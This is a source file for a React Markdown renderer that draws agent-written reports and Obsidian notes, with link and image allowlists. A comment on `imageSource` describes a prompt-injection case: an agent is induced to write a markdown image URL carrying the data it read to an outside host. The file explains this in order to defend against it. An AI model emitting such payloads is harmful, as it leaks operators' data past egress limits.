"use client";

import { useId, useSyncExternalStore, type ReactNode } from "react";
import { Disclosure } from "./ui/Disclosure";
import { Table, TableWrap, TBody, Td, Th, THead, Tr } from "./ui/Table";

/**
 * Markdown, rendered without a markdown dependency.
 *
 * It began as the three headings a review is asked for — a shape this app
 * specified — grew into how each work cycle's final message is rendered and how
 * the orchestrator's own turns are, and now also carries the knowledge page.
 * Those two inputs are not the same thing and the difference is what shapes
 * everything below. A cycle's report is markdown nobody asked for: a model
 * writes it, and it carries fenced code, inline paths in backticks, numbered
 * steps and the occasional issue URL. A note is markdown somebody *chose*, in
 * Obsidian, using the whole of what Obsidian draws — callouts, tables, task
 * lists, footnotes, tags, `==highlights==`, `[[wikilinks]]`. Text this renderer
 * does not understand falls through as prose, which on a report is a marker
 * left visible and on a vault is the page failing at its one job: a note whose
 * callouts, tables and checkboxes all render as literal punctuation reads as a
 * file that was never rendered at all.
 *
 * So this covers Obsidian's *markdown*, and deliberately not its *rendering
 * plugins*. Four things are left undone rather than guessed at, and each is a
 * dependency or a route rather than a parser: `$…$` and `$$…$$` need a TeX
 * layout engine; a ```mermaid fence needs a diagram renderer (it renders as the
 * code it is, which is honest); `![[note]]` transclusion needs a second fetch
 * and a recursion guard; and a vault-relative image needs a file-serving route
 * with the containment `resolveInMount` does for a folder — so a relative
 * `![](…)` is its alt text. So is a remote one, with a link beside it: drawing
 * it would be a request to wherever the text pointed, made with no click, and
 * `imageSource` says which images are drawn at all. Raw HTML stays refused; see
 * below.
 *
 * A dependency was considered and not added. This is string handling that emits
 * React nodes, so there is no `dangerouslySetInnerHTML` and no sanitiser to
 * keep current — which matters precisely because the input is model-written and
 * unreviewed, and because a vault is written into by the very agents this app
 * spawns. Importing a parser to turn that into raw markup would be the one
 * change here that could make it dangerous rather than merely plain. The link
 * support below is where that stops being theoretical, which is why `safeHref`
 * is a scheme allowlist and an unknown scheme renders as its own literal text.
 *
 * Local imports are relative and never `@/`: `tsconfig.test.json` emits plain
 * CommonJS and nothing rewrites the alias at runtime, so a tested component may
 * only import relatively. The three it takes are kit primitives that import
 * nothing but React themselves, and each is here because the alternative is
 * writing out a recipe that already exists — `Disclosure` is what a `<details>`
 * in this app is, and `Table`'s `stack` plus a `label` per cell is the whole of
 * what keeps a table readable below the breakpoint.
 */

/* ------------------------------------------------------------------ */
/* Blocks                                                              */
/* ------------------------------------------------------------------ */

type Align = "left" | "center" | "right";

type ItemBlock = {
  kind: "item";
  /** "•" or "3." — what is drawn in the marker column. */
  marker: string;
  ordered: boolean;
  /** How many levels in, counted by `depthFor`. */
  depth: number;
  text: string;
  /**
   * `- [ ]` or `- [x]`. **Absent** on an ordinary bullet rather than `null`,
   * so a plain item is the same object it has always been.
   */
  task?: boolean;
};

type QuoteBlock = {
  kind: "quote";
  /** A callout's type, lowercased. `null` for an ordinary blockquote. */
  callout: string | null;
  /** A callout's own first line. `""` where none was written. */
  title: string;
  /** The `+`/`-` after the type. `null` where the callout does not fold. */
  fold: "open" | "closed" | null;
  /** The quoted text with one `>` level taken off, parsed again on the way out. */
  body: string;
};

type TableBlock = {
  kind: "table";
  head: string[];
  /** One entry per column; `null` where the delimiter row stated no alignment. */
  align: (Align | null)[];
  rows: string[][];
};

type FootnoteBlock = { kind: "footnote"; id: string; text: string };

type Block =
  | { kind: "code"; text: string; lang?: string }
  | { kind: "heading"; level: number; text: string }
  | ItemBlock
  | QuoteBlock
  | TableBlock
  | FootnoteBlock
  | { kind: "rule" }
  | { kind: "text"; text: string }
  | { kind: "gap" };

const FENCE = /^\s*(`{3,}|~{3,})(.*)$/;
const COMMENT_LINE = /^\s*%%\s*$/;
const HEADING = /^(#{1,6})\s+/;
/**
 * A heading's closing `###` and the whitespace in front of it.
 *
 * `(?:^|(?<=\S))` pins `\s+` to the start of its run. Left off, the pattern is
 * tried from every space in the run, and on a heading whose tail is not hashes
 * each of those attempts backtracks through the whole run: 11.1 s on one 120 KB
 * heading, in a tab that re-renders on every poll.
 */
const CLOSING_HASHES = /(?:^|(?<=\S))\s+#+$/;
const BULLET = /^[-*+]\s+/;
const ORDERED = /^(\d+)[.)]\s+/;
// `$` as well as a space: `- [ ]` with nothing after it is the empty row a
// template leaves for the reader to fill in, and it is a checkbox in Obsidian.
const TASK = /^\[([ xX])\](?:\s+|$)/;
const RULE = /^(?:-{3,}|\*{3,}|_{3,})$/;
const SETEXT = /^(?:={2,}|-{2,})$/;
const QUOTE = /^\s{0,3}>\s?/;
const CALLOUT = /^\[!([A-Za-z][\w-]*)\]([+-]?)\s*(.*)$/;
const FOOTNOTE_DEF = /^\[\^([^\]\s]+)\]:\s*(.*)$/;
const INDENT = /^[ \t]*/;
const SPACE = /\s/;

/**
 * An Obsidian block id — `^a-quoted-line` at the end of a line — is an anchor
 * rather than words, so it is taken off what is drawn. At least one letter is
 * required: `mc ^2` is arithmetic somebody wrote, and eating it would change
 * what the sentence says.
 *
 * A scan rather than `\s+\^[A-Za-z0-9-]*[A-Za-z][A-Za-z0-9-]*$`, which restarts
 * twice: from every space in the run before the caret, and — when the line does
 * not end in an id — back through the whole id at the caret. A 120 KB line of
 * either shape cost 5.4 s and 10.3 s. Taking the line's last `^` — the only one
 * this can use, a caret not being one of the characters an id is made of — and
 * walking its tail once is the same answer with nothing to restart.
 */
function stripBlockId(line: string): string {
  const caret = line.lastIndexOf("^");
  if (caret < 1 || !SPACE.test(line[caret - 1])) return line;
  let letters = 0;
  for (let i = caret + 1; i < line.length; i += 1) {
    const c = line[i];
    if ((c >= "A" && c <= "Z") || (c >= "a" && c <= "z")) letters += 1;
    else if (!((c >= "0" && c <= "9") || c === "-")) return line;
  }
  if (letters === 0) return line;
  // The run in front of the id goes with it, not just the id: `text. ^id` is
  // drawn as `text.`, and those spaces belong to the anchor, not the words.
  let start = caret - 1;
  while (start > 0 && SPACE.test(line[start - 1])) start -= 1;
  return line.slice(0, start);
}

function indentWidth(line: string): number {
  const lead = INDENT.exec(line)?.[0] ?? "";
  return lead.replace(/\t/g, "    ").length;
}

/**
 * How far in this item sits, against the columns of the list already open.
 *
 * Markdown's indent width is ambiguous — a note nests under two spaces as
 * readily as under four, and one file does both — so a level counted as
 * "column ÷ 4" has to assume a convention and is then wrong about the other
 * one, which silently re-parents somebody's steps. What is unambiguous is the
 * *order* of the columns seen so far, so that is what a level is here: further
 * in than the line above opens one, back out closes however many it has to.
 *
 * Mutates `columns`, which is the running state of one list; `blocksOf` clears
 * it at every block that ends a list.
 */
function depthFor(columns: number[], width: number): number {
  while (columns.length > 0 && width < columns[columns.length - 1]) columns.pop();
  if (columns.length === 0 || width > columns[columns.length - 1]) columns.push(width);
  return columns.length - 1;
}

/**
 * One table row's cells. A `\|` is a pipe the author wanted rather than a cell
 * boundary, so the split is a scan rather than `String.split`.
 */
function splitRow(line: string): string[] {
  const inner = line.trim().replace(/^\|/, "").replace(/(?<!\\)\|$/, "");
  const cells: string[] = [];
  let cell = "";
  for (let i = 0; i < inner.length; i += 1) {
    if (inner[i] === "\\" && inner[i + 1] === "|") {
      cell += "|";
      i += 1;
      continue;
    }
    if (inner[i] === "|") {
      cells.push(cell.trim());
      cell = "";
      continue;
    }
    cell += inner[i];
  }
  cells.push(cell.trim());
  return cells;
}

/**
 * A GFM table starting at `start`, or `null` where the two lines are not one.
 *
 * Both lines have to carry a pipe: without that test a paragraph followed by a
 * setext `---` is a one-column table, which is a heading silently turned into a
 * grid.
 */
function tableAt(lines: string[], start: number): { block: TableBlock; end: number } | null {
  const delimLine = lines[start + 1];
  if (!lines[start].includes("|") || !delimLine?.includes("|")) return null;

  const head = splitRow(lines[start]);
  const delim = splitRow(delimLine);
  if (delim.length !== head.length) return null;
  if (!delim.every((cell) => /^:?-+:?$/.test(cell))) return null;

  const align = delim.map((cell): Align | null => {
    const left = cell.startsWith(":");
    const right = cell.endsWith(":");
    if (left && right) return "center";
    if (right) return "right";
    if (left) return "left";
    return null;
  });

  const rows: string[][] = [];
  let i = start + 2;
  for (; i < lines.length; i += 1) {
    if (!lines[i].trim() || !lines[i].includes("|")) break;
    const cells = splitRow(lines[i]);
    // A short row is padded and a long one cut, so the grid stays rectangular
    // whatever was typed — the alternative is a `<td>` count that disagrees
    // with the header and a table the browser lays out somewhere else.
    rows.push(head.map((_, c) => cells[c] ?? ""));
  }
  return { block: { kind: "table", head, align, rows }, end: i - 1 };
}

/** A run of `>`-stripped lines, as a plain quote or as the callout it declares. */
function quoteBlock(quoted: string[]): QuoteBlock {
  const head = CALLOUT.exec(quoted[0]?.trim() ?? "");
  if (!head) {
    return { kind: "quote", callout: null, title: "", fold: null, body: quoted.join("\n") };
  }
  return {
    kind: "quote",
    callout: head[1].toLowerCase(),
    title: head[3].trim(),
    fold: head[2] === "-" ? "closed" : head[2] === "+" ? "open" : null,
    body: quoted.slice(1).join("\n"),
  };
}

/**
 * Lines to blocks. Exported for the test, which is about the fence state
 * machine rather than about any of the styling below it.
 */
export function blocksOf(text: string): Block[] {
  const lines = text.split("\n");
  const out: Block[] = [];
  const columns: number[] = [];
  const endList = () => {
    columns.length = 0;
  };

  for (let i = 0; i < lines.length; i += 1) {
    const line = lines[i];
    const trimmed = line.trim();

    const fence = FENCE.exec(line);
    if (fence) {
      const marker = fence[1][0];
      const lang = fence[2].trim().split(/\s+/)[0] ?? "";
      const body: string[] = [];
      let j = i + 1;
      for (; j < lines.length; j += 1) {
        const close = FENCE.exec(lines[j]);
        // A closer carries no info string, so a second ```ts inside an open
        // fence is code rather than the end of it.
        if (close && close[1][0] === marker && !close[2].trim()) break;
        body.push(lines[j]);
      }
      // An unterminated fence still renders everything it opened over. Dropping
      // it would end a work cycle's report in silence, which reads as a cycle
      // that had nothing to say rather than as markup this did not understand —
      // and a run killed mid-sentence is exactly when a fence is left open.
      out.push(lang ? { kind: "code", text: body.join("\n"), lang } : { kind: "code", text: body.join("\n") });
      endList();
      i = j;
      continue;
    }

    // `%%` on its own line opens a comment block. It is not a gap: a comment
    // between two items must not split the list somebody wrote around it.
    if (COMMENT_LINE.test(line)) {
      let j = i + 1;
      while (j < lines.length && !COMMENT_LINE.test(lines[j])) j += 1;
      i = j;
      continue;
    }

    if (!trimmed) {
      out.push({ kind: "gap" });
      continue;
    }

    if (QUOTE.test(line)) {
      const quoted: string[] = [];
      let j = i;
      for (; j < lines.length && QUOTE.test(lines[j]); j += 1) {
        quoted.push(lines[j].replace(QUOTE, ""));
      }
      out.push(quoteBlock(quoted));
      endList();
      i = j - 1;
      continue;
    }

    if (trimmed.includes("|")) {
      const table = tableAt(lines, i);
      if (table) {
        out.push(table.block);
        endList();
        i = table.end;
        continue;
      }
    }

    const foot = FOOTNOTE_DEF.exec(trimmed);
    if (foot) {
      const parts = [foot[2]];
      // An indented line under a definition continues it, which is how a
      // footnote of two sentences is written.
      let j = i + 1;
      while (
        j < lines.length &&
        lines[j].trim() &&
        indentWidth(lines[j]) >= 2 &&
        !FOOTNOTE_DEF.test(lines[j].trim())
      ) {
        parts.push(lines[j].trim());
        j += 1;
      }
      out.push({ kind: "footnote", id: foot[1], text: parts.join("\n") });
      endList();
      i = j - 1;
      continue;
    }

    const heading = HEADING.exec(trimmed);
    if (heading) {
      out.push({
        kind: "heading",
        level: heading[1].length,
        text: stripBlockId(trimmed.replace(HEADING, "").replace(CLOSING_HASHES, "")),
      });
      endList();
      continue;
    }

    // A rule under a paragraph is a setext heading rather than a rule, which is
    // what Obsidian draws for it too. Checked before `RULE` because `---`
    // spells both.
    const above = out[out.length - 1];
    if (SETEXT.test(trimmed) && above?.kind === "text") {
      out[out.length - 1] = {
        kind: "heading",
        level: trimmed.startsWith("=") ? 1 : 2,
        text: above.text,
      };
      endList();
      continue;
    }
    if (RULE.test(trimmed)) {
      out.push({ kind: "rule" });
      endList();
      continue;
    }

    const ordered = ORDERED.exec(trimmed);
    if (ordered || BULLET.test(trimmed)) {
      const rest = trimmed.replace(ordered ? ORDERED : BULLET, "");
      const task = TASK.exec(rest);
      out.push({
        kind: "item",
        // The number is kept rather than bulleted away: "run this third" is the
        // information in an ordered list, and a bullet throws it away.
        marker: ordered ? `${ordered[1]}.` : "•",
        ordered: Boolean(ordered),
        depth: depthFor(columns, indentWidth(line)),
        text: stripBlockId(task ? rest.replace(TASK, "") : rest),
        ...(task ? { task: task[1] !== " " } : {}),
      });
      continue;
    }

    // An indented line with no marker under an item is the rest of that item's
    // sentence, not a paragraph that ends the list.
    if (indentWidth(line) >= 2 && above?.kind === "item") {
      out[out.length - 1] = { ...above, text: `${above.text}\n${stripBlockId(trimmed)}` };
      continue;
    }

    out.push({ kind: "text", text: stripBlockId(trimmed) });
    endList();
  }

  return out;
}

/* ------------------------------------------------------------------ */
/* Inline                                                              */
/* ------------------------------------------------------------------ */

/**
 * One alternation, written a line at a time because it is now seventeen of
 * them. Order matters only where two alternatives can start at the same
 * character, since the scan is leftmost-first: the escape leads so a `\*` is
 * never an emphasis marker, code comes before everything so a URL — or a
 * `[[wikilink]]` — inside backticks stays a literal string, and the longer
 * emphasis runs come before the shorter ones they are a prefix of.
 *
 * Asterisk emphasis requires a non-space after the marker so that arithmetic
 * and a lone separator stay literal. Underscore emphasis additionally refuses a
 * word character on either outside edge, which is the whole of why
 * `snake_case_name` survives: the middle `_` is inside a word, so it can
 * neither open nor close, and the identifiers this text is mostly about are not
 * quietly corrupted. That rule needs a lookbehind, which is older in every
 * engine than the `light-dark()` this app's entire palette is written in.
 *
 * A tag refuses a preceding word character for the same reason (`C#` is a
 * language) and requires a letter somewhere (`#42` is an issue number).
 *
 * No bracketed body may contain a `[`, and that is what keeps a line linear.
 * The scan tries every alternative at every `[`, so a body that could cross
 * the next `[` rescanned the rest of the line from each one: 60 KB of `[` with
 * no `]` took 1.4 s to render, and a stuck tab is what a model's runaway line
 * costs the operator. Stopping at the next `[` means each character is read
 * from one opener at most. It is also CommonMark's answer to `[a [b](url)` —
 * the link is `b`, the innermost bracket, where this used to make it `a [b` —
 * and no link stops rendering: link text holding a balanced `[x]` never was
 * one, since its body stopped at the first `]` either way.
 */
const INLINE = new RegExp(
  [
    /\\[\\`*_~=[\]()#!|^{}<>+.-]/,
    /``[^\n]+?``/,
    /`[^`\n]+`/,
    /%%[^\n]*?%%/,
    /!?\[\[[^\][\n]+\]\]/,
    /!\[[^\][\n]*\]\([^\s()]*\)/,
    /\[\^[^\][\s]+\]/,
    /\[[^\][\n]+\]\([^\s()]*\)/,
    /\*\*\*[^\s*][^*\n]*\*\*\*/,
    /\*\*[^\s*][^*\n]*\*\*/,
    /\*[^\s*][^*\n]*\*/,
    /(?<![A-Za-z0-9_])__[^\s_][^_\n]*__(?![A-Za-z0-9_])/,
    /(?<![A-Za-z0-9_])_[^\s_][^_\n]*_(?![A-Za-z0-9_])/,
    /~~[^\s~][^~\n]*~~/,
    /==[^\s=][^=\n]*==/,
    /(?<![\w#&/])#[A-Za-z0-9_/-]*[A-Za-z_][A-Za-z0-9_/-]*/,
    /https?:\/\/[^\s<>"']+/,
  ]
    .map((part) => part.source)
    .join("|"),
  "g",
);

const MD_LINK = /^!?\[([^\][\n]*)\]\(([^\s()]*)\)$/;
const WIKILINK = /^!?\[\[([^\][\n]+)\]\]$/;

/** A `[[Target#Heading|label]]`, taken apart. */
export type Wikilink = {
  /** `![[…]]` rather than `[[…]]`. */
  embed: boolean;
  /** What the link resolves against. `""` for `[[#Heading]]`, a same-note link. */
  target: string;
  /** `Heading` or `^block-id`, without the `#`. `null` where none was written. */
  heading: string | null;
  /** What is drawn: the explicit `|label`, or the target exactly as written. */
  label: string;
};

/**
 * What a caller's vault says about one wikilink.
 *
 * Three cases rather than a nullable href, because three is what a reader has
 * to tell apart and collapsing any two of them lies. `other` is a target that
 * exists and is not a page — an embedded image, a tag — and rendering it as
 * broken would report a healthy vault as a broken one; `missing` is a link that
 * goes nowhere, and rendering it as ordinary text is the failure this whole
 * extension exists to fix.
 */
export type WikilinkResolution =
  | { kind: "note"; href: string }
  | { kind: "other" }
  | { kind: "missing" };

type Resolve = ((link: Wikilink) => WikilinkResolution) | undefined;

/**
 * What every renderer below needs and neither half of which is a block.
 *
 * `ids` is one instance's own prefix, from `useId`. Footnote anchors are the
 * only ids this file emits and the chat page draws a dozen `Markdown`s at once,
 * so a bare `#fn-1` would be a link that lands in whichever turn rendered
 * first — a jump to the wrong note's footnote, which looks like a footnote that
 * disagrees with the sentence above it.
 *
 * `footnotes` is every definition in the document, by the order it was written
 * in. A reference is drawn as its number rather than its label — `[^why]` is a
 * name for the author, and a superscript "why" beside a word reads as the word
 * having been cut short — and one with no definition behind it is not in the
 * map, which is what keeps it literal text instead of a link to nowhere.
 */
type Ctx = {
  resolve: Resolve;
  ids: string;
  footnotes: Map<string, number>;
  /**
   * Whether a `> [!type]-` may become a real fold here.
   *
   * A nested disclosure is on this app's never-used list and on the vault's,
   * for the same reason: a fold inside a fold is a control the reader has to
   * find twice. `RunOutput` already renders every earlier cycle's report inside
   * one, so a model writing Obsidian's fold syntax into a report would build
   * the nesting from the inside — and a callout's body clears this again, so an
   * author cannot build it either. Where folding is refused the callout renders
   * **open**, which is the safe direction: hiding is the last move.
   */
  canFold: boolean;
  /**
   * The reading measure a top-level block wears, or `""` for none.
   *
   * On the context rather than read from the module const at each call site, so
   * that a nested render can clear it: a blockquote and a callout are already
   * inside a box the measure has bounded, and capping their children a second
   * time would narrow the text by the box's own padding for no reason.
   */
  measure: string;
  /**
   * The page's own origin, or `null` where there is no page: on the server and
   * in a test. On the context because `imageSource` needs it and `inline` is a
   * function rather than a component, so it cannot ask for it itself.
   */
  origin: string | null;
};

/** Class strings joined, skipping the empty ones — `measure` is often empty. */
function cls(...parts: string[]): string {
  return parts.filter(Boolean).join(" ");
}

/**
 * Exported for the test. A wikilink's parts are positional and silent when
 * misread: an alias taken as a heading points the link at a note that exists,
 * and a `|label` swallowed into the target breaks one that resolves.
 */
export function parseWikilink(token: string): Wikilink | null {
  const inner = WIKILINK.exec(token)?.[1];
  if (inner === undefined) return null;

  // Split on the *first* pipe only: Obsidian allows a label containing one, and
  // a display string is not something to reject a link over.
  const pipe = inner.indexOf("|");
  const addressed = (pipe === -1 ? inner : inner.slice(0, pipe)).trim();
  const label = pipe === -1 ? "" : inner.slice(pipe + 1).trim();

  const hash = addressed.indexOf("#");
  const target = (hash === -1 ? addressed : addressed.slice(0, hash)).trim();
  const heading = hash === -1 ? null : addressed.slice(hash + 1).trim() || null;

  // `[[|x]]` addresses nothing. Rendering it as a link would give the reader
  // something to press that no vault can answer for.
  if (!target && !heading) return null;

  return { embed: token.startsWith("!"), target, heading, label: label || addressed };
}

/**
 * The one place model-written text becomes something clickable.
 *
 * A scheme allowlist rather than a `javascript:` denylist: the set of schemes a
 * browser will execute is not fixed and not ours to track, where the set worth
 * linking to here is three long. Anything else keeps its markers and renders as
 * its own literal text — visible, inert, and not quietly deleted, because a
 * link this refused to make is worth seeing.
 */
function safeHref(url: string): string | null {
  const href = url.trim();
  const scheme = /^([a-z][a-z0-9+.-]*):/i.exec(href)?.[1]?.toLowerCase();
  if (!scheme) return null;
  return scheme === "http" || scheme === "https" || scheme === "mailto" ? href : null;
}

/**
 * Which `![](…)` is drawn, and from where: a `data:image/` URI, or a URL on the
 * page's own origin. Exported for the test.
 *
 * An `<img>` is fetched the moment it is drawn, with no click, from wherever
 * the text pointed — and the text is a model's. A chat turn is written by a
 * child whose job is reading untrusted issues, pull requests and files, so a
 * prompt injection that gets `![](https://host/?d=<what it read>)` into a turn
 * has the operator's browser deliver that query string as soon as the poll
 * draws the partial text, from outside every egress limit the container has.
 * A `data:` URI fetches nothing and the page's own origin is this app, so
 * those two are drawn; anything else is a link the reader can choose to follow
 * (see `image`). `img-src 'self' data:` in `next.config.ts` is the same rule
 * enforced by the browser, for a renderer that forgets this one.
 *
 * Relative URLs are refused with everything else rather than counted as
 * same-origin: in a note they are vault-relative, so they would resolve
 * against this app's routes and fetch the wrong thing — see the module doc.
 */
export function imageSource(url: string, origin: string | null): string | null {
  const src = url.trim();
  if (/^data:image\//i.test(src)) return src;
  if (origin === null || safeHref(src) === null) return null;
  let parsed: URL;
  try {
    parsed = new URL(src);
  } catch {
    // An absolute URL the browser cannot parse is not one it would load.
    return null;
  }
  return parsed.origin === origin ? src : null;
}

/**
 * Trailing sentence punctuation is not part of a bare URL. The characters cut
 * here are not dropped — `inline` rewinds its cursor, so they are emitted by
 * the next run of plain text.
 */
function trimUrlTail(url: string): string {
  // Asked of the whole URL once rather than of the prefix still under
  // consideration per `)`, which is what the old `includes` asked and what made
  // a bare URL followed by a long run of them quadratic: 88 ms at 120 KB, and
  // 2.0 s at the 576 KB that takes it past a rendered frame.
  const openParen = url.lastIndexOf("(");
  let end = url.length;
  while (end > 0) {
    const c = url[end - 1];
    if (".,;:!?".includes(c)) {
      end -= 1;
      continue;
    }
    // A closing paren belongs to the URL only if the URL opened one.
    if (c === ")" && (openParen < 0 || openParen >= end)) {
      end -= 1;
      continue;
    }
    break;
  }
  return url.slice(0, end);
}

const LINK_CLASS =
  "text-accent underline decoration-accent/40 underline-offset-2 [overflow-wrap:anywhere] hover:decoration-accent";

function link(href: string, label: string, key: string): ReactNode {
  return (
    // New tab: everything linked from here is somewhere else (an issue, a run
    // log on GitHub), and losing the conversation to a misclick is the cost of
    // the alternative.
    <a key={key} href={href} target="_blank" rel="noreferrer noopener" className={LINK_CLASS}>
      {label}
    </a>
  );
}

/**
 * An `![alt](url)`: drawn where `imageSource` allows it, and otherwise the alt
 * text — which is what the author wrote the image to say — followed by the URL
 * as a link, labelled with the whole URL because what the reader is deciding
 * is whether to send a request to it. A URL `safeHref` refuses is the alt text
 * alone, as it always was.
 */
function image(alt: string, url: string, key: string, ctx: Ctx): ReactNode {
  const src = imageSource(url, ctx.origin);
  if (src) {
    return (
      <img
        key={key}
        src={src}
        alt={alt}
        loading="lazy"
        referrerPolicy="no-referrer"
        className="my-2 max-w-full rounded-sm border border-line"
      />
    );
  }
  const href = safeHref(url);
  if (!href) return alt;
  return (
    <span key={key}>
      {alt && `${alt} `}
      {link(href, href, `${key}:a`)}
    </span>
  );
}

/**
 * A broken link has to be visible without colour: a dotted underline is the
 * cue, the warn colour reinforces it, and the suffix is what carries it to a
 * reader who gets neither.
 */
const BROKEN_CLASS =
  "text-warn underline decoration-dotted decoration-warn underline-offset-2 [overflow-wrap:anywhere]";

function wikilink(token: string, key: string, ctx: Ctx): ReactNode {
  // No resolver means no vault to resolve against, so the token stays its own
  // literal text — which is what every caller predating this prop already got,
  // and is why adding the prop changed none of them.
  if (!ctx.resolve) return token;
  const parsed = parseWikilink(token);
  if (!parsed) return token;

  const found = ctx.resolve(parsed);
  // The label is text the author wrote, so it is scanned like any other: an
  // alias reading `[[Long Note Title|Wallace et al. (2022, **n = 352**)]]` is
  // one of the few places a citation carries its own emphasis, and a label is
  // the one string here that never contains another wikilink to recurse into.
  const label = inline(parsed.label, `${key}:l`, ctx);

  if (found.kind === "note") {
    return (
      // Same tab, unlike `link()`: a wikilink goes to another note on the page
      // it was pressed from, where an external URL goes somewhere else entirely.
      // A plain href rather than a router call, so this file keeps its promise
      // of importing nothing that reaches the app — the page delegates the
      // click and navigates.
      <a key={key} href={found.href} className={LINK_CLASS}>
        {label}
      </a>
    );
  }
  // A target that exists and is not a page: an embedded image, a tag. It is not
  // broken, so it must not be marked as broken.
  if (found.kind === "other") return label;

  return (
    <span key={key} className={BROKEN_CLASS}>
      {label}
      <span className="sr-only"> — broken link</span>
    </span>
  );
}

/**
 * The text inside an emphasis run, scanned again or taken as written.
 *
 * `INLINE` is one flat alternation, so a `**` token swallows everything up to
 * its closing pair — a bolded wikilink then reaches `<strong>` as the literal
 * characters `[[Coding Principles]]`, which is precisely the "renders as
 * ordinary text" failure this file exists to avoid. Vaults do write them:
 * 213 of the 13,100 wikilinks in the one measured here are inside emphasis.
 *
 * Rescanning is gated on there being a vault to ask, so a caller with no
 * resolver — every caller that predates wikilinks, and every model-written
 * report — renders exactly as it did before.
 */
function emphasised(inner: string, key: string, ctx: Ctx): ReactNode {
  return ctx.resolve ? inline(inner, key, ctx) : inner;
}

/** A tag chip. Not a link: nothing in this file knows where a vault's tag lives. */
const TAG_CLASS =
  "rounded-sm bg-inset px-1 py-px font-mono text-[0.85em] text-ink-muted [overflow-wrap:anywhere]";

function anchorId(prefix: string, id: string): string {
  return `${prefix}-fn-${id.replace(/[^A-Za-z0-9_-]/g, "_")}`;
}

function inline(text: string, key: string, ctx: Ctx): ReactNode[] {
  const out: ReactNode[] = [];
  let cut = 0;

  for (const match of text.matchAll(INLINE)) {
    // `typeof` rather than `?? cut`: which of `RegExpExecArray` (index: number)
    // and `RegExpMatchArray` (index?: number) `matchAll` resolves to depends on
    // the TypeScript version, and this narrows correctly under both.
    const at = typeof match.index === "number" ? match.index : cut;
    if (at > cut) out.push(text.slice(cut, at));
    const token = match[0];
    const id = `${key}:${at}`;
    cut = at + token.length;

    if (token.startsWith("\\")) {
      // The escape is consumed and the character it protected is emitted as
      // itself, which is the whole point of writing one.
      out.push(token.slice(1));
      continue;
    }
    if (token.startsWith("%%")) continue;
    if (token.startsWith("`")) {
      const fence = token.startsWith("``") ? 2 : 1;
      out.push(
        <code
          key={id}
          className="rounded-sm bg-inset px-1 py-px font-mono text-[0.9em] text-ink [overflow-wrap:anywhere]"
        >
          {token.slice(fence, -fence).trim()}
        </code>,
      );
      continue;
    }
    if (token.startsWith("[[") || token.startsWith("![[")) {
      out.push(wikilink(token, id, ctx));
      continue;
    }
    if (token.startsWith("![")) {
      const md = MD_LINK.exec(token);
      out.push(md ? image(md[1], md[2], id, ctx) : token);
      continue;
    }
    if (token.startsWith("[^")) {
      const ref = token.slice(2, -1);
      const number = ctx.footnotes.get(ref);
      // A reference nobody defined stays the characters the author typed, for
      // the reason a dangling wikilink is marked rather than linked: a marker
      // that goes nowhere is worse than one that is visibly unfinished.
      if (number === undefined) {
        out.push(token);
        continue;
      }
      out.push(
        <sup key={id}>
          <a href={`#${anchorId(ctx.ids, ref)}`} className={LINK_CLASS}>
            {number}
          </a>
        </sup>,
      );
      continue;
    }
    if (token.startsWith("[")) {
      const md = MD_LINK.exec(token);
      const href = md ? safeHref(md[2]) : null;
      out.push(md && href ? link(href, md[1], id) : token);
      continue;
    }
    if (token.startsWith("***")) {
      out.push(
        <strong key={id} className="font-semibold text-ink">
          <em>{emphasised(token.slice(3, -3), id, ctx)}</em>
        </strong>,
      );
      continue;
    }
    if (token.startsWith("**") || token.startsWith("__")) {
      out.push(
        <strong key={id} className="font-semibold text-ink">
          {emphasised(token.slice(2, -2), id, ctx)}
        </strong>,
      );
      continue;
    }
    if (token.startsWith("*") || token.startsWith("_")) {
      out.push(<em key={id}>{emphasised(token.slice(1, -1), id, ctx)}</em>);
      continue;
    }
    if (token.startsWith("~~")) {
      out.push(
        <s key={id} className="text-ink-muted">
          {emphasised(token.slice(2, -2), id, ctx)}
        </s>,
      );
      continue;
    }
    if (token.startsWith("==")) {
      out.push(
        // `<mark>`'s UA style is a fixed yellow that reads as a foreign object
        // in both schemes, so the tone comes from the palette instead.
        <mark key={id} className="rounded-sm bg-warn/25 px-0.5 text-ink">
          {emphasised(token.slice(2, -2), id, ctx)}
        </mark>,
      );
      continue;
    }
    if (token.startsWith("#")) {
      // A tag is a vault concept, so it is drawn only where there is a vault.
      // In a work cycle's report `#done` is a word somebody wrote.
      out.push(
        ctx.resolve ? (
          <span key={id} className={TAG_CLASS}>
            {token}
          </span>
        ) : (
          token
        ),
      );
      continue;
    }

    const url = trimUrlTail(token);
    const href = safeHref(url);
    // Rewound so the punctuation this dropped is emitted as text, not lost.
    cut = at + url.length;
    out.push(href ? link(href, url, id) : url);
  }

  if (cut < text.length) out.push(text.slice(cut));
  return out;
}

/**
 * Inline text that may hold the author's own line breaks.
 *
 * A newline inside a paragraph is a `<br>` rather than a space, which is what
 * Obsidian's reading view draws with its default settings — and which is also
 * the smaller change from what this used to do, since every line was its own
 * `<p>` and a hard-wrapped sentence came out with a paragraph gap in the middle
 * of it.
 */
function inlineLines(text: string, key: string, ctx: Ctx): ReactNode[] {
  const out: ReactNode[] = [];
  text.split("\n").forEach((line, i) => {
    if (i > 0) out.push(<br key={`${key}:br${i}`} />);
    out.push(...inline(line, `${key}:${i}`, ctx));
  });
  return out;
}

/* ------------------------------------------------------------------ */
/* Rendering                                                           */
/* ------------------------------------------------------------------ */

/**
 * The reading measure, worn by the blocks that hold sentences and by nothing
 * else.
 *
 * A note is read in the wide column of a two-column grid, so a paragraph with
 * nothing capping it runs to whatever the window is — and a line the eye has to
 * track back across is the one typographic failure that gets *worse* on a
 * better display. 68ch is the measure the kit already spells wherever it holds
 * a sentence — `max-w-[68ch]`, on `ui/Hint`, on `ui/List`'s description and on
 * the knowledge page's own intro paragraph — so this is that column's existing
 * answer rather than a second one.
 *
 * A class on each block rather than one on the root, because the three things
 * that legitimately want the whole column — a table, a fenced block and a
 * figure — are children of that root, and a `max-width` on a parent is not
 * something a child can hand back.
 */
const MEASURE = "max-w-[68ch]";

/**
 * A paragraph that is nothing but a drawable image is a figure, and a figure is
 * the third thing the measure does not cap: a diagram squeezed to the width of
 * the prose is a diagram nobody can read.
 *
 * `MD_LINK` and `imageSource` rather than a second pattern, so this answers the
 * same question `inline` does a few lines later — an `![](…)` this will not
 * draw is its alt text and perhaps a link, which is prose and belongs at the
 * measure like any other.
 */
function isFigure(text: string, origin: string | null): boolean {
  const only = text.trim();
  if (!only.startsWith("!")) return false;
  const image = MD_LINK.exec(only);
  return image !== null && imageSource(image[2], origin) !== null;
}

/**
 * Four visual steps over three ranks, which is deliberate on both counts.
 *
